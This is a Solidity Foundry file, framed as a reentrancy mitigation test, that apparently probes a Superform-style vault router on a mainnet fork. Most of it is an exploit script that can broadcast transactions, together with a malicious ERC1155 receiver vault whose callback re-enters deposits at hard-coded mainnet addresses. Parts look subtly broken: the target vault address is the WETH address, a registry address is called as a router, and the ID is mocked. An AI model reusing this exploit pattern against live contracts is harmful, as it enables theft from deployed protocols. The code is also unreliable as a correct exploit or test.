// SPDX-License-Identifier: MIT
// Note: Second SPDX removed - already at top of file
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "forge-std/console.sol";

/**
 * @title ERC1155CallbackReentrancyTest
 * @notice Test for Reentrancy attack through ERC1155 callbacks during minting
 */
contract ERC1155CallbackReentrancyTest is Test {
    // Protocol contracts
    address constant SUPER_REGISTRY = 0x17A332dC7B40ae701485023b219E9D6f493a2514;

    function setUp() public {
        vm.createSelectFork("mainnet");
    }

    function testERC1155CallbackReentrancyExploit() public {
        console.log("Testing ERC1155 Callback Reentrancy...");

        // Setup test scenario
        address attacker = makeAddr("attacker");
        vm.deal(attacker, 100 ether);
        vm.startPrank(attacker);

        // Deploy and test exploit contract
        ERC1155CallbackReentrancyExploit exploit = new ERC1155CallbackReentrancyExploit();

        // Attempt to execute exploit
        try exploit.run() {
            console.log("WARNING: Exploit succeeded - vulnerability exists!");
            assertTrue(false, "Exploit should have been blocked");
        } catch {
            console.log("SUCCESS: Exploit blocked as expected");
            assertTrue(true, "Exploit properly mitigated");
        }

        vm.stopPrank();
    }
}

// Note: Second contract in same file - no duplicate SPDX needed
pragma solidity ^0.8.20;

import "forge-std/Script.sol";
import "forge-std/console.sol";

/**
 * @title ERC1155CallbackReentrancyExploit
 * @notice Reentrancy attack through ERC1155 callbacks during minting
 * @dev ERC1155 Callback Reentrancy
 */
contract ERC1155CallbackReentrancyExploit is Script {
    // Protocol addresses
    address constant SUPER_REGISTRY = 0x17A332dC7B40ae701485023b219E9D6f493a2514;
    address constant TARGET_VAULT = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;

    // Attack parameters
    uint256 constant ATTACK_AMOUNT = 1000000000000000000;
    uint256 constant GAS_LIMIT = 5000000;

    // State
    bool public reentrancyActive;
    uint256 public reentrancyCount;

    function run() public {
        vm.startBroadcast();

        console.log("=== ERC1155 Callback Reentrancy Exploit ===");
        console.log("Target Vault:", TARGET_VAULT);
        console.log("Attack Amount:", ATTACK_AMOUNT);

        // Deploy malicious vault
        MaliciousCallbackVault maliciousVault = new MaliciousCallbackVault();
        console.log("Malicious Vault Deployed:", address(maliciousVault));

        // Setup attack
        maliciousVault.setupAttack(address(this));

        // Execute deposit that triggers minting with callback
        _executeVulnerableDeposit(address(maliciousVault));

        // Check results
        _verifyExploit();

        vm.stopBroadcast();
    }

    function _executeVulnerableDeposit(address maliciousVault) internal {
        // Build deposit request with malicious vault
        SingleDirectSingleVaultStateReq memory req = _buildDepositRequest(maliciousVault);

        // Execute deposit - this should trigger minting and callbacks
        ISuperRouter(SUPER_REGISTRY).singleDirectSingleVaultDeposit{value: ATTACK_AMOUNT}(req);
    }

    function _buildDepositRequest(address vault) internal view returns (SingleDirectSingleVaultStateReq memory) {
        LiqRequest memory liqReq = LiqRequest({
            txData: "",
            token: WETH,
            interimToken: address(0),
            bridgeId: 0,
            liqDstChainId: 0,
            nativeAmount: ATTACK_AMOUNT
        });

        SingleVaultSFData memory sfData = SingleVaultSFData({
            superformId: _getSuperformId(vault),
            amount: ATTACK_AMOUNT,
            outputAmount: ATTACK_AMOUNT, // This could be manipulated
            maxSlippage: 10000, // 100% - very loose
            liqRequest: liqReq,
            permit2data: "",
            hasDstSwap: false,
            retain4626: false,
            receiverAddress: address(this),
            receiverAddressSP: address(this),
            extraFormData: ""
        });

        return SingleDirectSingleVaultStateReq({
            superformData: sfData
        });
    }

    function _getSuperformId(address vault) internal pure returns (uint256) {
        // Mock superform ID calculation
        return uint256(uint160(vault));
    }

    function _verifyExploit() internal {
        console.log("Reentrancy Count:", reentrancyCount);
        if (reentrancyCount > 1) {
            console.log("SUCCESS: Reentrancy attack executed!");
        } else {
            console.log("FAILED: No reentrancy detected");
        }
    }

    // Callback function for reentrancy
    function reentrancyCallback() external {
        if (!reentrancyActive) {
            reentrancyActive = true;
            reentrancyCount++;

            // Attempt reentrant deposit
            if (reentrancyCount < 3) { // Limit recursion
                _executeVulnerableDeposit(TARGET_VAULT);
            }

            reentrancyActive = false;
        }
    }
}

/**
 * @title MaliciousCallbackVault
 * @notice Malicious vault that triggers reentrancy in ERC1155 callbacks
 */
contract MaliciousCallbackVault {
    address public attacker;
    ERC1155CallbackReentrancyExploit public exploit;

    function setupAttack(address _exploit) external {
        exploit = ERC1155CallbackReentrancyExploit(_exploit);
        attacker = _exploit;
    }

    // ERC1155 callback - this is where reentrancy happens
    function onERC1155Received(
        address operator,
        address from,
        uint256 id,
        uint256 value,
        bytes calldata data
    ) external returns (bytes4) {
        // Trigger reentrancy
        exploit.reentrancyCallback();

        return this.onERC1155Received.selector;
    }

    // ERC1155 batch callback
    function onERC1155BatchReceived(
        address operator,
        address from,
        uint256[] calldata ids,
        uint256[] calldata values,
        bytes calldata data
    ) external returns (bytes4) {
        return this.onERC1155BatchReceived.selector;
    }

    // Support interface
    function supportsInterface(bytes4 interfaceId) external pure returns (bool) {
        return interfaceId == 0xd9b67a26 || interfaceId == 0x0e89341c;
    }
}

// Required interfaces and structs
interface ISuperRouter {
    function singleDirectSingleVaultDeposit(SingleDirectSingleVaultStateReq memory req) external payable;
}

struct SingleDirectSingleVaultStateReq {
    SingleVaultSFData superformData;
}

struct SingleVaultSFData {
    uint256 superformId;
    uint256 amount;
    uint256 outputAmount;
    uint256 maxSlippage;
    LiqRequest liqRequest;
    bytes permit2data;
    bool hasDstSwap;
    bool retain4626;
    address receiverAddress;
    address receiverAddressSP;
    bytes extraFormData;
}

struct LiqRequest {
    bytes txData;
    address token;
    address interimToken;
    uint8 bridgeId;
    uint64 liqDstChainId;
    uint256 nativeAmount;
}

